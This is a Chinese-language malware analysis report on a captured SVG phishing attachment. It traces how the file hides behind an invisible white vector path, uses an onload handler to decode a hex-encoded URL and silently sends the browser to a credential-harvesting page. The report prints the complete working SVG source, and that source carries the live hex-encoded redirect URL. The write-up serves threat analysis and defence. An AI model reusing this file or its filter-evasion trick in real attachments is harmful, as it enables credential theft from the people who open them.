# [sample] Web 2025-03 含真实矢量路径掩护的 onload + hexToString 解码跳转 SVG 钓鱼实样（d7c17b9e）

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· SVG 附件走私（SVG Smuggling）+ 隐形矢量曲线掩护、十六进制 URL 编码与 `onload` 零点击自动跳转
* **活跃时间与地区**：首次捕获于 2025-03-12（来源池 `live_malwarebazaar`）；未发现针对特定国家或语言区的硬编码限制；单样本文件大小 `1,442` 字节
* **涉事软件与样本**：
  * **原始交付文件名**：`d7c17b9e274b724ad1a8c385173b0beba9ba0b3132e7b4aa47d7b8a31698d2bb.svg`
  * **恶意家族**：`SVG-Onload-HexRedirect-Phish`
  * **十六进制解码后外链跳转 URL**：`hxxps://yuv[.]soundestlink[.]com/ce/c/67c5e7f4c595933e3a3810a6/67ca30ce367f077bad430575/67ca30e7619056af18142731?signature=48066242ade76ea7075a1940be0c07e59fb4e6893e73bf3dee6df9bca116baeb`
  * **关联父级事件**：`[事件] 企业语音留言与DocuSign电子签SVG走私钓鱼及假MDM静默纳管`
  * **SHA-256**：`d7c17b9e274b724ad1a8c385173b0beba9ba0b3132e7b4aa47d7b8a31698d2bb`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-Onload-HexRedirect-Phish_d7c17b9e274b_d7c17b9e274b724ad1a8c385173b0beba9ba0b3132e7b4aa47d7b8a31698d2bb.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-Onload-HexRedirect-Phish_d7c17b9e274b724a.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：带真实贝塞尔曲线掩护的 SVG 附件投递与加载

* **行为序列与强迫交互**：
  1. 攻击者以业务附件形式向目标投递仅 `1,442` 字节的纯明文 XML/SVG 文件（无加密、无加壳）。
  2. 区别于完全不含图形元素的空壳跳转 SVG，该样本在主体内部嵌入了一组带有 `<g>` 变换矩阵和完整贝塞尔曲线数据的 `<path>` 矢量节点，但将填充颜色设为纯白 `style="fill:#fff;fill-opacity:1;..."`——在白色画布上视觉不可见，却可作为合法矢量图形垫片绕过“无矢量 `<path>` 节点”的粗粒度静态过滤规则。
* **真实诱骗原话 / 界面文案**：本样本本体为纯静默跳转型 SVG，文件内不包含任何可见提示文字或交互按钮；同类脱机文档跳板附件常见以“Secure Document Viewer”前置卡片诱导点击（见同序列参照截图）。

![阶段 1 实景（同序列真实样本参照，用于说明脱机文档跳板附件的前置诱导形态）：蓝框虚线卡片呈现 "Secure Document Viewer"、蓝色 "Click here to view document" 按钮及 "(Mobile device detected)"、"Protected content - Do not distribute" 说明](../../assets/samples/web/a7184bef3952_offline_browser.png)

#### 阶段 2：`onload` 事件触发 `hexToString` 解码并零点击自动跳转

* **行为序列与强迫交互**：
  1. 受害者在浏览器中打开该 `.svg` 附件的瞬间，根标签 `<svg ... onload="redirectToLink()">` 自动触发内联 JavaScript 函数 `redirectToLink()`，无需用户任何点击操作。
  2. 脚本调用自定义函数 `hexToString(hexUrl)`，将长 248 个字符的十六进制编码串按每两字符切分，经 `parseInt(byte, 16)` 与 `String.fromCharCode` 实时还原为完整目标 URL `hxxps://yuv[.]soundestlink[.]com/ce/c/67c5e7f4c595933e3a3810a6/67ca30ce367f077bad430575/67ca30e7619056af18142731?signature=48066242ade76ea7075a1940be0c07e59fb4e6893e73bf3dee6df9bca116baeb`，并立即通过 `window.location.href = url` 完成浏览器静默重定向。
* **真实诱骗原话 / 界面文案**：本阶段为加载即执行的静默跳转逻辑，无界面弹窗文案。

#### 阶段 3：跳转远端钓鱼落地页进行凭据收割（基于外链边界与同序列参照）

* **行为序列与强迫交互**：
  1. 需明确说明：本地 SVG 样本本身不包含密码输入框、表单或 UI 诱骗元素（`has_pwd_input=false`），实际的凭据收集发生在 `yuv[.]soundestlink[.]com` 跳转链路指向的远端落地页（远端落地页内容未落盘，属于样本外链边界）。
  2. 在该类企业文档/邮箱凭据钓鱼链中，重定向落地页通常会渲染出带有预填账号与口令框的高仿企业登录模态框，完成密码窃取。
* **真实诱骗原话 / 界面文案**：远端落地页原话未包含在本地 SVG 样本内；同序列企业文档口令验证页常见文案如 `"Enter password"`、`"This is a secured Document. Login to Access Document!"` 与 `"Download"` 按钮（见同序列参照截图）。

![阶段 3 实景（同序列真实样本参照，用于说明重定向落地后的企业文档密码验证模态框）：页面展示预填邮箱、"Enter password" 提示、密码输入框与蓝色 "Download" 按钮](../../assets/samples/web/8f04100e8545_offline_browser.png)

---

### 真实样本静态逆向与代码对抗特征

* **完整样本源码实证（1,442 字节纯文本 XML/SVG）**：样本未采用任何压缩或打包混淆，源码直接暴露了 `<svg onload="redirectToLink()">` 事件挂载、`hexToString` 十六进制解码器（源码中零明文 `http`/`https` 字符串）以及白色隐形贝塞尔矢量路径掩护：

```xml
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<svg
   xmlns="http://www.w3.org/2000/svg"
   version="1.1"
   width="537.40002"
   height="231.93333"
   viewBox="0 0 537.40002 231.93333"
   onload="redirectToLink()">
   
   <script type="text/javascript">
      function hexToString(hex) {
         return hex.match(/.{1,2}/g).map(byte => String.fromCharCode(parseInt(byte, 16))).join('');
      }

      function redirectToLink() {
         // Hex-encoded URL (Replace this with your actual hex-encoded URL)
         var hexUrl = "68747470733a2f2f7975762e736f756e646573746c696e6b2e636f6d2f63652f632f3637633565376634633539353933336533613338313061362f3637636133306365333637663037376261643433303537352f3637636133306537363139303536616631383134323733313f7369676e61747572653d34383036363234326164653736656137303735613139343062653063303765353966623465363839336537336266336465653664663962636131313662616562"; 
         var url = hexToString(hexUrl); // Convert hex to original string (URL)
         window.location.href = url; // Redirect
      }
   </script>

   <g transform="matrix(1.3333333,0,0,-1.3333333,0,231.93333)">
     <g transform="scale(0.1)">
       <path
         d="m 2015.26,0 c 1112.97,0 2015.25,389.41 2015.25,869.75 0,480.34 -902.28,869.74 -2015.25,869.74 C 902.273,1739.49 0,1350.09 0,869.75 0,389.41 902.273,0 2015.26,0"
         style="fill:#fff;fill-opacity:1;fill-rule:nonzero;stroke:none"/>
     </g>
   </g>
</svg>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无（本篇为基于本地在野捕获实样字节级逆向的独立样本分析档案，样本来源池为 `live_malwarebazaar`）
* **真实下载样本**：
  * `MalwareBazaar` 捕获实样（`live_malwarebazaar`，`2025-03-12`）｜完整 SHA-256：`d7c17b9e274b724ad1a8c385173b0beba9ba0b3132e7b4aa47d7b8a31698d2bb`
  * 本地归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-Onload-HexRedirect-Phish_d7c17b9e274b_d7c17b9e274b724ad1a8c385173b0beba9ba0b3132e7b4aa47d7b8a31698d2bb.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-Onload-HexRedirect-Phish_d7c17b9e274b724a.svg`
